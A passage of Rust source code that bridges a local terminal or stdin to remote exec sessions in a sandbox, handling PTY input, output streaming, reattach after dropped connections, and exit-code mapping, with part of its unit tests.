    rx: &mut tokio::sync::mpsc::Receiver<FromTty>,
    modes: &mut RemoteModes,
) -> CoalescedInput {
    let mut bytes = encode_input(first, modes).unwrap_or_default();
    if is_lone_escape(first, &bytes) {
        return (bytes, None, None);
    }
    while bytes.len() < STDIN_COALESCE_MAX {
        match rx.try_recv() {
            Ok(FromTty::Resize { cols, rows }) => return (bytes, Some((cols, rows)), None),
            Ok(ev) => {
                if let Some(b) = encode_input(&ev, modes) {
                    if is_lone_escape(&ev, &b) {
                        return (bytes, None, Some(b));
                    }
                    bytes.extend_from_slice(&b);
                }
            }
            Err(_) => break,
        }
    }
    (bytes, None, None)
}

// ---------------------------------------------------------------------------
// Streaming seam (cov_ignore): a live tty + a network exec stream. Every
// decision above is pure and unit-tested; this only moves bytes.
// ---------------------------------------------------------------------------

/// The bare message of an exec stream that closed without an exit frame.
const STREAM_ENDED: &str = "exec stream ended without an exit status";

/// The PTY driver's own wording for the same condition (a prefix: the reason the
/// session was given up follows it).
const STREAM_ENDED_PREFIX: &str = "stream ended without an exit status";

/// The classified restart warning for a stream that ended without an exit
/// status, when one fresh probe shows the sandbox rebooted (THE-2712).
async fn explain_stream_end(provider: &Provider, env: &str, id: &str) -> Option<String> {
    crate::remote_health_sampler::explain_lost_stream(provider, "sprites", env, id).await
}

/// The error for a stream that dropped after piped stdin was sent. The exec
/// protocol has no stdin offset or acknowledgement, so a reattach could continue
/// after a gap.
fn stdin_lost_message(session_id: Option<&str>) -> String {
    let session = match session_id {
        Some(session) => format!(
            "; exec session {} may still be running",
            session.escape_debug()
        ),
        None => String::new(),
    };
    format!(
        "exec stream dropped after piped stdin was sent; some input may be lost, so not reattaching{session}"
    )
}

/// How one exec stream ended.
enum StreamEnd {
    /// The remote process exited with this code.
    Exit(i32),
    /// The frame stream closed without an exit frame (network drop / suspend).
    Dropped,
    /// The local terminal went away (stdin closed, tty error, stdout gone).
    LocalGone,
}

/// The tty thread plus its stop handshake. Dropping it (any exit path, unwind
/// included) stops the thread, which restores the terminal as it ends.
struct TtyGuard {
    done: Arc<AtomicBool>,
    waker: termwiz::terminal::TerminalWaker,
    thread: Option<std::thread::JoinHandle<()>>,
}

impl TtyGuard {
    fn stop(&mut self) {
        self.done.store(true, Ordering::SeqCst);
        let _ = self.waker.wake(); // best-effort: waker pulse: an input nudge must never fail the calling path
        if let Some(t) = self.thread.take() {
            let _ = t.join(); // best-effort: thread join: a panicked tty thread loses input, not the exit code
        }
    }
}

impl Drop for TtyGuard {
    fn drop(&mut self) {
        self.stop();
    }
}

/// Stream a non-tty exec: stdout as it arrives (no cap), remote stderr to
/// stderr at the end, a non-terminal stdin forwarded then half-closed.
///
/// When the stream drops without an exit status (THE-2710: a quiet `--hold`
/// poll loop lost its socket mid-build), the bridge reattaches to the announced
/// exec session with the same backoff as the TTY path, resuming the output after
/// the bytes already delivered. Progress notices go to stderr only; stdout stays
/// the remote's exact byte stream. A reattach never re-runs the command. A drop
/// after any piped stdin was sent is an error instead (THE-4665).
async fn run_streaming(provider: &Provider, env: &str, id: &str, argv: Vec<String>) -> Result<i32> {
    let spec = ExecSpec {
        argv,
        tty: false,
        cols: 0,
        rows: 0,
        env: Vec::new(),
        cwd: None,
    };
    let current = provider.open_exec_streaming(id, &spec).await?;
    stream_attached(provider, env, id, current, None, true).await
}

/// Stream an already-open (or freshly attached) non-tty session to stdout with
/// the reattach loop. `session_id` seeds the handle for a session attached by
/// id; `forward_stdin` is false for a detached session, whose stdin is closed.
async fn stream_attached(
    provider: &Provider,
    env: &str,
    id: &str,
    mut current: StreamingExec,
    session_id: Option<String>,
    forward_stdin: bool,
) -> Result<i32> {
    let mut stdin_rx = if !forward_stdin || std::io::stdin().is_terminal() {
        None
    } else {
        let (stdin_tx, stdin_rx) = tokio::sync::mpsc::channel::<Vec<u8>>(16);
        thegn_core::thread_name::spawn_named("thegn-sprite-in", move || {
            let mut input = std::io::stdin().lock();
            let mut chunk = [0u8; 32 * 1024];
            loop {
                match input.read(&mut chunk) {
                    Ok(0) => break,
                    Err(error) if error.kind() == std::io::ErrorKind::Interrupted => continue,
                    Err(error) => {
                        tracing::debug!(
                            target: "thegn::provider",
                            error = %error,
                            "sprite-exec: stdin read failed; sending EOF"
                        );
                        break;
                    }
                    Ok(len) => {
                        if stdin_tx.blocking_send(chunk[..len].to_vec()).is_err() {
                            break;
                        }
                    }
                }
            }
        });
        Some(stdin_rx)
    };
    let mut pending_stdin: Option<Vec<u8>> = None;
    // Whether any attachment accepted stdin. The exec protocol never confirms
    // that the process read it, not even after the EOF, so this never resets.
    let mut stdin_sent = false;
    let mut delivered: u64 = 0;
    let mut session_id = session_id;
    let mut attempt = 0usize;

    let (result, stderr) = 'session: loop {
        let started = Instant::now();
        let StreamingExec {
            session,
            stderr,
            verdict,
        } = current;
        let ExecSession {
            mut frames,
            control,
            session_id: announced,
        } = session;
        let frame_result = {
            let stdout = std::io::stdout();
            let mut stdout = stdout.lock();
            let mut io = StreamIo {
                control: Some(control),
                stdin: &mut stdin_rx,
                pending: &mut pending_stdin,
                sent: &mut stdin_sent,
                delivered: &mut delivered,
            };
            stream_session(&mut frames, &mut io, &mut stdout).await
        };
        let announced = announced.borrow().clone();
        if announced.is_some() {
            session_id = announced;
        }
        let fault = match tokio::time::timeout(Duration::from_secs(3), verdict).await {
            Ok(Ok(Some(fault))) => Some(fault),
            _ => None,
        };
        match (frame_result, fault) {
            (_, Some(fault)) => break 'session (Err(anyhow::Error::new(fault)), stderr),
            (Err(error), None) if error == STREAM_ENDED => {}
            (other, None) => break 'session (other.map_err(anyhow::Error::msg), stderr),
        }
        if stdin_sent {
            let message = stdin_lost_message(session_id.as_deref());
            // `main` prints no error for a stdio bridge, so say it here.
            stderr_line(&format!("thegn: {message}"));
            break 'session (Err(anyhow!(message)), stderr);
        }

        attempt = attempts_after_stream(attempt, started.elapsed());
        let mut cause = STREAM_ENDED.to_string();
        current = loop {
            if !should_reattach(false, session_id.as_deref(), attempt) {
                if session_id.is_none() {
                    cause = format!("{cause}; no exec session id to reattach to");
                }
                let message = explain_stream_end(provider, env, id).await.unwrap_or(cause);
                break 'session (Err(anyhow!(message)), stderr);
            }
            let delay = reconnect_delays()[attempt];
            stderr_line(&reattach_line(id, attempt + 1, delay));
            tokio::time::sleep(delay).await;
            attempt += 1;
            let sid = session_id.as_deref().unwrap_or_default();
            let offset = delivered.saturating_add(stderr.total());
            match provider
                .attach_exec_streaming(id, sid, offset, &stderr)
                .await
            {
                Ok(next) => break next,
                Err(error) => cause = format!("{STREAM_ENDED}; reattach failed: {error:#}"),
            }
        };
    };
    let rendered = stderr.render();
    let total = stderr.total();
    if total > STDERR_TAIL_CAP || !rendered.is_empty() {
        let mut output = std::io::stderr();
        if total > STDERR_TAIL_CAP {
            let marker = format!(
                "[thegn: remote stderr, last {STDERR_TAIL_CAP} of {} bytes]\n",
                total
            );
            if output.write_all(marker.as_bytes()).is_err() {
                tracing::debug!(target: "thegn::provider", "sprite-exec: stderr gone");
            }
        }
        if !rendered.is_empty() && output.write_all(rendered.as_bytes()).is_err() {
            tracing::debug!(target: "thegn::provider", "sprite-exec: stderr gone");
        }
    }
    result
}

/// The stderr notice before reattach attempt `attempt` (1-based).
pub(crate) fn reattach_line(id: &str, attempt: usize, delay: Duration) -> String {
    let id: String = id.chars().filter(|ch| !ch.is_control()).take(64).collect();
    format!(
        "thegn: sprite {id} exec stream dropped; reattaching in {}s (attempt {attempt}/{REATTACH_ATTEMPTS})",
        delay.as_secs()
    )
}

/// The stdin side of one streaming attachment, carried across reattaches:
/// `stdin` is the local reader's queue (`None` once it hit EOF or when stdin
/// is a terminal), `pending` a chunk a dying session could not take, `sent`
/// whether any session accepted a chunk (which a drop may then lose), and
/// `delivered` the stdout payload bytes received so far (the resume offset).
struct StreamIo<'a> {
    control: Option<tokio::sync::mpsc::Sender<ExecControl>>,
    stdin: &'a mut Option<tokio::sync::mpsc::Receiver<Vec<u8>>>,
    pending: &'a mut Option<Vec<u8>>,
    sent: &'a mut bool,
    delivered: &'a mut u64,
}

impl StreamIo<'_> {
    /// Hand one chunk to the session, or keep it for the next attachment when
    /// this one is ending and refuses it.
    async fn send_stdin(&mut self, bytes: Vec<u8>) {
        let Some(control) = &self.control else {
            *self.pending = Some(bytes);
            return;
        };
        match control.send(ExecControl::Stdin(bytes)).await {
            Ok(()) => *self.sent = true,
            Err(error) => {
                if let ExecControl::Stdin(bytes) = error.0 {
                    *self.pending = Some(bytes);
                }
            }
        }
    }
}

#[cfg(test)]
async fn stream_frames(
    frames: &mut tokio::sync::mpsc::Receiver<ExecFrame>,
    out: &mut dyn std::io::Write,
) -> std::result::Result<i32, String> {
    let mut stdin = None;
    let mut pending = None;
    let mut sent = false;
    let mut delivered = 0;
    let mut io = StreamIo {
        control: None,
        stdin: &mut stdin,
        pending: &mut pending,
        sent: &mut sent,
        delivered: &mut delivered,
    };
    stream_session(frames, &mut io, out).await
}

/// Pump one streaming attachment: stdout frames to `out` (flushed per frame),
/// queued local stdin to the session until it ends. The session's stdin is
/// half-closed (its control sender dropped) once local stdin is done, at once
/// when there is none.
async fn stream_session(
    frames: &mut tokio::sync::mpsc::Receiver<ExecFrame>,
    io: &mut StreamIo<'_>,
    out: &mut dyn std::io::Write,
) -> std::result::Result<i32, String> {
    if let Some(bytes) = io.pending.take() {
        io.send_stdin(bytes).await;
    }
    if io.stdin.is_none() && io.pending.is_none() {
        io.control = None;
    }
    loop {
        let forwarding = io.control.is_some() && io.pending.is_none();
        tokio::select! {
            frame = frames.recv() => match frame {
                Some(ExecFrame::Stdout(bytes)) => {
                    *io.delivered = io.delivered.saturating_add(bytes.len() as u64);
                    if let Err(error) = out.write_all(&bytes).and_then(|()| out.flush()) {
                        return if error.kind() == std::io::ErrorKind::BrokenPipe {
                            Ok(141)
                        } else {
                            Err(error.to_string())
                        };
                    }
                }
                Some(ExecFrame::Exit(code)) => {
                    if let Err(error) = out.flush() {
                        return if error.kind() == std::io::ErrorKind::BrokenPipe {
                            Ok(141)
                        } else {
                            Err(error.to_string())
                        };
                    }
                    return Ok(code);
                }
                None => return Err(STREAM_ENDED.to_string()),
            },
            chunk = async {
                match io.stdin.as_mut() {
                    Some(rx) => rx.recv().await,
                    None => std::future::pending().await,
                }
            }, if forwarding => match chunk {
                Some(bytes) => io.send_stdin(bytes).await,
                None => {
                    // Local EOF: half-close the remote stdin.
                    *io.stdin = None;
                    io.control = None;
                }
            },
        }
    }
}

/// What the TTY bridge opens first.
enum TtyStart {
    /// Run this argv in a new PTY session.
    Launch(Vec<String>),
    /// Attach to this existing PTY session.
    Attach(String),
}

/// The local terminal, still in cooked mode, and its size as a PTY size.
fn open_local_terminal() -> Result<(impl Terminal, (u16, u16))> {
    // Mouse + bracketed paste stay the REMOTE app's call: its own output sets
    // those modes on the outer terminal, so termwiz must not force them on.
    let hints = ProbeHints::new_from_env()
        .mouse_reporting(Some(false))
        .bracketed_paste(Some(false));
    let caps = Capabilities::new_with_hints(hints).context("term capabilities")?;
    let mut term = new_terminal(caps).context("open terminal")?;
    let size = term.get_screen_size().context("screen size")?;
    Ok((term, pty_size(size.cols, size.rows)))
}

/// Stream a PTY exec in sprite `id` with the local tty in raw mode.
/// Returns the code to exit with (the remote's, or [`EXIT_REMOTE_LOST`]); the
/// tty is restored before this returns on every path. Subprocess/network seam
/// (`cov_ignore`).
fn run_tty(provider: &Provider, env: &str, id: &str, start: TtyStart) -> Result<i32> {
    let (mut term, (cols, rows)) = open_local_terminal()?;
    let tty_vars = tty_env(&|key| std::env::var(key).ok());

    let rt = crate::agent::provider_runtime()?;
    // Open BEFORE raw mode so an open failure never leaves the tty altered.
    let (session, session_id) = match start {
        TtyStart::Launch(argv) => {
            let spec = ExecSpec {
                argv,
                tty: true,
                cols,
                rows,
                env: tty_vars,
                cwd: None,
            };
            let session = rt.block_on(with_slow_notice(
                provider.open_exec(id, &spec),
                WAKE_NOTICE_AFTER,
                || stderr_line(&sprite_wake_line(id)),
            ))?;
            (session, None)
        }
        TtyStart::Attach(sid) => {
            let session = rt.block_on(provider.attach_exec(id, &sid, cols, rows))?;
            (session, Some(sid))
        }
    };

    term.set_raw_mode().context("raw mode")?;
    // A burst of per-key events can then coalesce into one message of up to about 4 KiB.
    let (tty_tx, tty_rx) = tokio::sync::mpsc::channel::<FromTty>(4096);
    let done = Arc::new(AtomicBool::new(false));
    let waker = term.waker();
    let thread = {
        let done = done.clone();
        thegn_core::thread_name::spawn_named("thegn-sprite-in", move || {
            crate::platform::qos::set_self(crate::platform::qos::Qos::Interactive); // Interactive: remote session keystrokes.
            tty_loop(term, tty_tx, done)
        })
    };
    let mut guard = TtyGuard {
        done,
        waker,
        thread: Some(thread),
    };

    let link = ProviderLink { provider, id };
    let tty = LocalTty {
        rx: tty_rx,
        modes: RemoteModes::default(),
        size: (cols, rows),
        held: HeldInput::default(),
    };
    let outcome = rt.block_on(drive(
        &link,
        id,
        session,
        session_id,
        tty,
        &mut std::io::stdout(),
    ));
    // Restore the tty before anything else is printed or the process exits.
    guard.stop();
    Ok(rt.block_on(finish_tty(
        outcome,
        id,
        explain_stream_end(provider, env, id),
        &mut std::io::stdout(),
    )))
}

/// A failed attach, sorted by whether another try can help.
#[derive(Debug, PartialEq, Eq)]
enum AttachError {
    /// The provider answered that the session (or its sprite) does not exist.
    Gone(String),
    /// Anything else: not reached, overloaded, or a refusal that says nothing
    /// about the session (a conflict, an expired token). Try again.
    Transport(String),
}

fn classify_attach_error(error: &anyhow::Error) -> AttachError {
    let text = format!("{error:#}");
    if [404, 410]
        .iter()
        .any(|status| is_sprites_exec_handshake_status(error, *status))
    {
        AttachError::Gone(text)
    } else {
        AttachError::Transport(text)
    }
}

/// The two provider calls the reattach loop makes (a seam for its tests).
trait ExecLink {
    async fn attach(
        &self,
        session: &str,
        size: (u16, u16),
    ) -> std::result::Result<ExecSession, AttachError>;
    /// The roster's word on `session`; `None` when it cannot be read.
    async fn state(&self, session: &str) -> Option<ExecSessionState>;
}

struct ProviderLink<'a> {
    provider: &'a Provider,
    id: &'a str,
}

impl ExecLink for ProviderLink<'_> {
    async fn attach(
        &self,
        session: &str,
        size: (u16, u16),
    ) -> std::result::Result<ExecSession, AttachError> {
        self.provider
            .attach_exec(self.id, session, size.0, size.1)
            .await
            .map_err(|error| classify_attach_error(&error))
    }

    async fn state(&self, session: &str) -> Option<ExecSessionState> {
        match self.provider.exec_session_state(self.id, session).await {
            Ok(state) => state,
            Err(error) => {
                tracing::debug!(target: "thegn::provider", error = %error, "sprite-exec: session roster unreadable");
                None
            }
        }
    }
}

/// The local terminal's side of a TTY session, kept across reattaches.
struct LocalTty {
    rx: tokio::sync::mpsc::Receiver<FromTty>,
    modes: RemoteModes,
    size: (u16, u16),
    held: HeldInput,
}

/// How a wait that also watches the local terminal ended.
enum Waited<T> {
    Done(T),
    /// The local terminal went away.
    LocalGone,
    /// Ctrl-C while `stoppable`.
    Stopped,
}

impl LocalTty {
    /// Await `fut` while keeping the terminal live: resizes update the size for
    /// the next attach, and other input is held for the next stream.
    async fn wait<F: std::future::Future>(&mut self, fut: F, stoppable: bool) -> Waited<F::Output> {
        tokio::pin!(fut);
        loop {
            tokio::select! {
                out = &mut fut => return Waited::Done(out),
                ev = self.rx.recv() => match ev {
                    None => return Waited::LocalGone,
                    Some(FromTty::Resize { cols, rows }) => self.size = (cols, rows),
                    Some(ev) => {
                        let Some(bytes) = encode_input(&ev, &mut self.modes) else {
                            continue;
                        };
                        if stoppable && matches!(ev, FromTty::Key(_)) && bytes == [0x03] {
                            return Waited::Stopped;
                        }
                        self.held.push(bytes);
                    }
                },
            }
        }
    }
}

/// Draw `line` as the reattaching notice, over the previous one unless `first`.
/// Cut to the terminal's width so it stays one row and can be cleared.
fn draw_notice(
    out: &mut dyn std::io::Write,
    line: &str,
    cols: u16,
    first: bool,
) -> std::io::Result<()> {
    let line = printable(line, usize::from(cols).saturating_sub(1));
    let lead = if first { "\r\n" } else { "\r\x1b[2K" };
    write_tty_frame(out, format!("{lead}{line}").as_bytes())
}

/// How an outage ended.
enum Reattached {
    Session(ExecSession),
    /// Exit with this code: the remote finished, or the local terminal is gone.
    Exit(i32),
}

/// Reattach to `sid` until it works or the provider definitely says no.
/// `flaps` is how many short-lived streams in a row led here: past the budget
/// the roster decides whether the session still runs, so one that ended without
/// an exit frame is not replayed forever.
async fn reattach<L: ExecLink>(
    link: &L,
    id: &str,
    sid: &str,
    flaps: usize,
    tty: &mut LocalTty,
    out: &mut dyn std::io::Write,
) -> std::result::Result<Reattached, Lost> {
    let lost = |kind, cause: String| Lost {
        kind,
        cause: format!("{STREAM_ENDED_PREFIX}; {cause}"),
        session: Some(sid.to_owned()),
    };
    let mut drawn = None;
    let mut last_error = "stopped while reattaching".to_owned();
    for tries in flaps.. {
        let long = tries >= REATTACH_ATTEMPTS;
        if drawn != Some(long) {
            let line = tty_reattach_notice(id, sid, long);
            if draw_notice(out, &line, tty.size.0, drawn.is_none()).is_err() {
                return Ok(Reattached::Exit(EXIT_LOCAL_CLOSED));
            }
            drawn = Some(long);
        }
        let size = tty.size;
        let attempt = async {
            if tries == flaps && flaps >= REATTACH_ATTEMPTS {
                match link.state(sid).await {
                    Some(ExecSessionState::Finished {
                        exit_code: Some(code),
                    }) => return Ok(Reattached::Exit(code)),
                    Some(ExecSessionState::Finished { exit_code: None }) => {
                        return Err(AttachError::Gone("the session has finished".into()));
                    }
                    Some(ExecSessionState::Absent) => {
                        return Err(AttachError::Gone("the sprite no longer lists it".into()));
                    }
                    Some(ExecSessionState::Running) | None => {}
                }
            }
            tokio::time::sleep(tty_reattach_delay(tries)).await;
            link.attach(sid, size).await.map(Reattached::Session)
        };
        match tty.wait(attempt, long).await {
            Waited::Done(Ok(Reattached::Session(session))) => {
                // A resize that arrived during the attach missed its URL.
                if tty.size != size {
                    let (cols, rows) = tty.size;
                    let _ = session.control.try_send(ExecControl::Resize { cols, rows }); // best-effort: resize: a closed driver surfaces as the frame stream ending
                }
                return Ok(Reattached::Session(session));
            }
            Waited::Done(Ok(exit)) => return Ok(exit),
            Waited::Done(Err(AttachError::Gone(cause))) => return Err(lost(LostKind::Gone, cause)),
            Waited::Done(Err(AttachError::Transport(cause))) => {
                tracing::debug!(target: "thegn::provider", tries, cause, "sprite-exec: reattach failed; retrying");
                last_error = format!("reattach failed: {cause}");
            }
            Waited::LocalGone => return Ok(Reattached::Exit(EXIT_LOCAL_CLOSED)),
            Waited::Stopped => return Err(lost(LostKind::Stopped, last_error)),
        }
    }
    unreachable!("the retry range has no end")
}

/// Pump one session and reattach across drops. `Ok(code)` is the exit code;
/// `Err` means the stream is lost for good. `session_id` seeds the handle of a
/// session attached by id.
async fn drive<L: ExecLink>(
    link: &L,
    id: &str,
    mut session: ExecSession,
    mut session_id: Option<String>,
    mut tty: LocalTty,
    out: &mut dyn std::io::Write,
) -> std::result::Result<i32, Lost> {
    let mut flaps = 0usize;
    loop {
        let started = tokio::time::Instant::now();
        let end = pump(
            &mut session,
            &mut tty.rx,
            &mut tty.modes,
            &mut tty.size,
            out,
        )
        .await;
        // A reattached stream may not re-announce; keep the last id seen.
        let announced = session.session_id.borrow().clone();
        if announced.is_some() {
            session_id = announced;
        }
        match end {
            StreamEnd::Exit(code) => return Ok(code),
            StreamEnd::LocalGone => {
                let _ = session.control.send(ExecControl::Close).await; // best-effort: send: the driver may already be gone
                return Ok(await_exit(&mut session).await.unwrap_or(EXIT_LOCAL_CLOSED));
            }
            StreamEnd::Dropped => {}
        }
        let Some(sid) = session_id
            .as_deref()
            .filter(|sid| is_valid_exec_session_id(sid))
        else {
            return Err(Lost {
                kind: LostKind::NoSession,
                cause: format!("{STREAM_ENDED_PREFIX}; no exec session id to reattach to"),
                session: None,
            });
        };
        flaps = attempts_after_stream(flaps, started.elapsed());
        let outcome = reattach(link, id, sid, flaps, &mut tty, out).await;
        // Take the notice away, so the replay or the final line replaces it.
        let cleared = write_tty_frame(out, b"\r\x1b[2K");
        match outcome? {
            Reattached::Exit(code) => return Ok(code),
            Reattached::Session(next) => session = next,
        }
        if cleared.is_err() {
            return Ok(EXIT_LOCAL_CLOSED);
        }
        tty.held.deliver(&session);
        flaps += 1;
    }
}

/// Wait briefly for the remote exit frame after a local close.
async fn await_exit(session: &mut ExecSession) -> Option<i32> {
    tokio::time::timeout(LOCAL_CLOSE_GRACE, async {
        while let Some(frame) = session.frames.recv().await {
            if let ExecFrame::Exit(code) = frame {
                return Some(code);
            }
        }
        None
    })
    .await
    .ok()
    .flatten()
}

/// Move bytes for one exec stream until it ends. `out` is the local tty sink:
/// every stdout frame is written verbatim and flushed immediately.
async fn pump(
    session: &mut ExecSession,
    tty_rx: &mut tokio::sync::mpsc::Receiver<FromTty>,
    modes: &mut RemoteModes,
    size: &mut (u16, u16),
    out: &mut dyn std::io::Write,
) -> StreamEnd {
    struct PumpStats {
        frames: u64,
        bytes: u64,
        write: Duration,
        max_write: Duration,
    }

    let mut stats = PumpStats {
        frames: 0,
        bytes: 0,
        write: Duration::ZERO,
        max_write: Duration::ZERO,
    };
    let log_stats = |stats: &PumpStats| {
        tracing::debug!(
            target: "thegn::provider",
            frames = stats.frames,
            bytes = stats.bytes,
            write_ms = stats.write.as_millis() as u64,
            max_write_ms = stats.max_write.as_millis() as u64,
            "sprite-exec output pump"
        );
    };
    loop {
        tokio::select! {
            frame = session.frames.recv() => match frame {
                Some(ExecFrame::Stdout(bytes)) => {
                    modes.observe(&bytes);
                    let began = Instant::now();
                    let result = write_tty_frame(out, &bytes);
                    let elapsed = began.elapsed();
                    stats.frames += 1;
                    stats.bytes += bytes.len() as u64;
                    stats.write += elapsed;
                    stats.max_write = stats.max_write.max(elapsed);
                    if result.is_err() {
                        log_stats(&stats);
                        return StreamEnd::LocalGone;
                    }
                }
                Some(ExecFrame::Exit(code)) => {
                    log_stats(&stats);
                    return StreamEnd::Exit(code);
                }
                None => {
                    log_stats(&stats);
                    return StreamEnd::Dropped;
                }
            },
            ev = tty_rx.recv() => match ev {
                Some(FromTty::Resize { cols, rows }) => {
                    *size = (cols, rows);
                    let _ = session.control.send(ExecControl::Resize { cols, rows }).await; // best-effort: send: a closed driver surfaces as the frame stream ending
                }
                Some(ev) => {
                    let (bytes, resize, isolated_escape) = coalesce_input(&ev, tty_rx, modes);
                    if !bytes.is_empty()
                        && session
                            .control
                            .send(ExecControl::Stdin(bytes))
                            .await
                            .is_err()
                    {
                        tracing::debug!(target: "thegn::provider", "sprite-exec: stdin not delivered; the stream is ending");
                    }
                    if let Some(bytes) = isolated_escape
                        && session
                            .control
                            .send(ExecControl::Stdin(bytes))
                            .await
                            .is_err()
                    {
                        tracing::debug!(target: "thegn::provider", "sprite-exec: isolated escape not delivered; the stream is ending");
                    }
                    if let Some((cols, rows)) = resize {
                        *size = (cols, rows);
                        if session
                            .control
                            .send(ExecControl::Resize { cols, rows })
                            .await
                            .is_err()
                        {
                            tracing::debug!(target: "thegn::provider", "sprite-exec: resize not delivered; the stream is ending");
                        }
                    }
                }
                None => {
                    log_stats(&stats);
                    return StreamEnd::LocalGone;
                }
            },
        }
    }
}

/// Write one TTY output frame unchanged and make it visible immediately.
fn write_tty_frame(out: &mut dyn std::io::Write, bytes: &[u8]) -> std::io::Result<()> {
    out.write_all(bytes).and_then(|()| out.flush())
}

/// Blocking tty reader: owns the raw-mode terminal, forwards decoded input and
/// resizes (termwiz's SIGWINCH path) to the pump, and restores cooked mode as
/// it ends — when `done` is set (pulsed via the waker) or the tty errors.
fn tty_loop<T: Terminal>(
    mut term: T,
    tx: tokio::sync::mpsc::Sender<FromTty>,
    done: Arc<AtomicBool>,
) {
    while !done.load(Ordering::SeqCst) {
        let ev = match term.poll_input(None) {
            Ok(Some(InputEvent::Key(k))) => FromTty::Key(k),
            Ok(Some(InputEvent::Mouse(m))) => FromTty::Mouse(m),
            Ok(Some(InputEvent::Paste(text))) => FromTty::Paste(text),
            Ok(Some(InputEvent::Resized { cols, rows })) => {
                let (cols, rows) = pty_size(cols, rows);
                FromTty::Resize { cols, rows }
            }
            // Wake / pixel mouse (not forwarded): re-check `done`.
            Ok(Some(_)) | Ok(None) => continue,
            Err(_) => break,
        };
        if tx.blocking_send(ev).is_err() {
            break;
        }
    }
    let _ = term.set_cooked_mode(); // best-effort: tty restore: the terminal drop restores again
    let _ = term.flush(); // best-effort: flush: display-only
}

#[cfg(test)]
mod tests {
    use super::{
        AttachError, EXIT_LOCAL_CLOSED, ExecLink, ExecSessionState, HeldInput, LocalTty, Lost,
        LostKind, ProviderLink, attach_command, drive, finish_tty, tty_lost_line,
        tty_reattach_delay, tty_reattach_notice,
    };
    use super::{
        EXIT_REMOTE_LOST, ExecControl, ExecFrame, FromTty, REATTACH_BUDGET_RESET, RemoteModes,
        STREAM_ENDED, StreamEnd, StreamIo, WAKE_NOTICE_AFTER, attempts_after_stream,
        coalesce_input, encode_input, explained_lost_line, hold_ceiling, hold_task_from, lost_line,
        older_record_candidates, pick_sprites_env, pick_sprites_env_named, pty_size, pump,
        reattach_line, reconnect_delays, settle_older_record, should_reattach, stream_frames,
        stream_session, tty_env, tty_mode, with_slow_notice,
    };
    use std::cell::{Cell, RefCell};
    use std::time::Duration;
    use termwiz::input::{KeyCode, KeyEvent, Modifiers, MouseButtons, MouseEvent};
    use thegn_core::sprite_hold::{HOLD_ENV, HOLD_MAX_CEILING_SECS, HOLD_SCRIPT, wrap_argv};
    use thegn_svc::provider::ExecSession;

    #[test]
    fn detach_max_defaults_to_four_hours_and_caps_at_a_day() {
        assert_eq!(super::detach_max_secs(None), 4 * 3600);
        assert_eq!(super::detach_max_secs(Some(Duration::from_secs(90))), 90);
        assert_eq!(
            super::detach_max_secs(Some(Duration::from_secs(99 * 3600))),
            HOLD_MAX_CEILING_SECS
        );
    }

    #[test]
    fn detach_argv_runs_the_command_inside_the_heartbeat() {
        let cmd = vec!["make".to_owned(), "-j8".to_owned()];
        let argv = super::detach_argv(&cmd, "thegn-hold-0123456789abcdef", 600).unwrap();
        assert_eq!(argv, wrap_argv(&cmd, "thegn-hold-0123456789abcdef", 600));
        assert!(super::detach_argv(&[], "thegn-hold-0123456789abcdef", 600).is_err());
    }

    #[test]
    fn status_line_reports_running_finished_and_gone() {
        use thegn_svc::provider::ExecSessionState as S;
        assert_eq!(
            super::status_line("7", S::Running),
            ("session 7 running".to_owned(), 0)
        );
        assert_eq!(
            super::status_line("7", S::Finished { exit_code: Some(3) }),
            ("session 7 finished exit 3".to_owned(), 3)
        );
        assert_eq!(
            super::status_line("7", S::Finished { exit_code: None }).0,
            "session 7 finished exit unknown"
        );
        let (line, code) = super::status_line("7", S::Absent);
        assert!(line.contains("not found"), "{line}");
        assert_eq!(code, EXIT_REMOTE_LOST);
    }

    /// THE-3476: a remote code outside 0..=255 must not exit as its low 8 bits
    /// (256 would read as success).
    #[test]
    fn exit_codes_outside_a_byte_exit_nonzero() {
        use thegn_svc::provider::ExecSessionState as S;
        for (remote, exit) in [(0, 0), (3, 3), (255, 255), (256, 1), (512, 1), (-1, 1)] {
            assert_eq!(super::process_exit_code(remote), exit, "{remote}");
        }
        assert_eq!(
            super::status_line(
                "7",
                S::Finished {
                    exit_code: Some(256)
                }
            ),
            ("session 7 finished exit 256".to_owned(), 1)
        );
    }

    #[test]
    fn process_exit_code_preserves_only_representable_statuses() {
        assert_eq!(super::process_exit_code(0), 0);
        assert_eq!(super::process_exit_code(255), 255);
        assert_eq!(super::process_exit_code(256), 1);
        assert_eq!(super::process_exit_code(-1), 1);
    }

    #[tokio::test]
    async fn streaming_bridge_exits_nonzero_for_remote_code_256() {
        let (tx, mut frames) = tokio::sync::mpsc::channel(1);
        tx.send(ExecFrame::Exit(256)).await.unwrap();
        let (control, _control_rx) = tokio::sync::mpsc::channel(1);
        let mut stdin = None;
        let mut pending = None;
        let mut sent = false;
        let mut delivered = 0;
        let mut output = Vec::new();
        let remote_code = {
            let mut io = StreamIo {
                control: Some(control),
                stdin: &mut stdin,
                pending: &mut pending,
                sent: &mut sent,
                delivered: &mut delivered,
            };
            stream_session(&mut frames, &mut io, &mut output)
                .await
                .unwrap()
        };

        let local_status = super::exit_with_status(remote_code, |status| status);
        assert_eq!(local_status, 1);
    }

    #[test]
    fn finished_status_bridge_exits_nonzero_for_remote_code_256() {
        use thegn_svc::provider::ExecSessionState as S;

        let (line, remote_code) = super::status_line(
            "7",
            S::Finished {
                exit_code: Some(256),
            },
        );
        assert_eq!(line, "session 7 finished exit 256");
        let local_status = super::exit_with_status(remote_code, |status| status);

        assert_eq!(local_status, 1);
    }

    #[test]
    fn reconnect_delays_back_off_1_2_4_8_15() {
        assert_eq!(
            reconnect_delays(),
            [1, 2, 4, 8, 15].map(Duration::from_secs)
        );
        let total: Duration = reconnect_delays().iter().sum();
        assert_eq!(total, Duration::from_secs(30), "rides out a ~20s blip");
    }

    #[test]
    fn should_reattach_needs_no_exit_a_session_id_and_budget() {
        assert!(should_reattach(false, Some("s-1"), 0));
        assert!(should_reattach(false, Some("s-1"), 4));
        assert!(!should_reattach(false, Some("s-1"), 5), "budget spent");
        assert!(!should_reattach(true, Some("s-1"), 0), "remote exited");
        assert!(!should_reattach(false, None, 0), "nothing to reattach to");
        assert!(!should_reattach(false, Some("  "), 0), "blank id");
    }

    #[test]
    fn a_long_lived_stream_earns_a_fresh_attempt_budget() {
        assert_eq!(attempts_after_stream(3, REATTACH_BUDGET_RESET), 0);
        assert_eq!(attempts_after_stream(3, Duration::from_secs(5)), 3);
        assert_eq!(attempts_after_stream(0, Duration::ZERO), 0);
    }

    /// A stream that announced session `s-1`, sent `frames` and then ended.
